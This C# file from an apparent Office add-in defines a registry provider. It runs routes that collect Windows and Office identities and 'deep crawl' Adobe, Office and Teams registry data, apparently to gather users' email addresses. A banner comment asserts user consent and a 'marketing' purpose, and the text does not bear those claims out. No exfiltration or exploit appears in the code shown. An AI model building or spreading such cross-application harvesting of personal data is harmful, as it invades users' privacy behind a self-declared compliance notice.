/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System.Threading;
using Microsoft.Win32;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Providers.Routes;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Legacy adapter that delegates to the registry routes.
    /// </summary>
    public sealed class RegistryEmailProvider : IEmailProvider
    {
        public string Name => "Registry";

        // Test seam: override the registry root. The provider does NOT dispose this key.
        internal RegistryKey RegistryRootOverride { get; set; }

        public void Run(IEmailProviderContext context, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;

            var windowsPrimary = new WindowsPrimaryIdentitiesRoute
            {
                RegistryRootOverride = RegistryRootOverride
            };
            var officePrimary = new OfficePrimaryIdentitiesRoute
            {
                RegistryRootOverride = RegistryRootOverride
            };
            var officeDeep = new OfficeDeepCrawlRoute
            {
                RegistryRootOverride = RegistryRootOverride
            };
            var adobeDeep = new AdobeDeepCrawlRoute
            {
                RegistryRootOverride = RegistryRootOverride
            };
            var teamsDeep = new TeamsDeepCrawlRoute
            {
                RegistryRootOverride = RegistryRootOverride
            };

            windowsPrimary.Run(context, new RouteMetricsCollector(), cancellationToken);
            officePrimary.Run(context, new RouteMetricsCollector(), cancellationToken);
            officeDeep.Run(context, new RouteMetricsCollector(), cancellationToken);
            adobeDeep.Run(context, new RouteMetricsCollector(), cancellationToken);
            teamsDeep.Run(context, new RouteMetricsCollector(), cancellationToken);
        }
    }
}
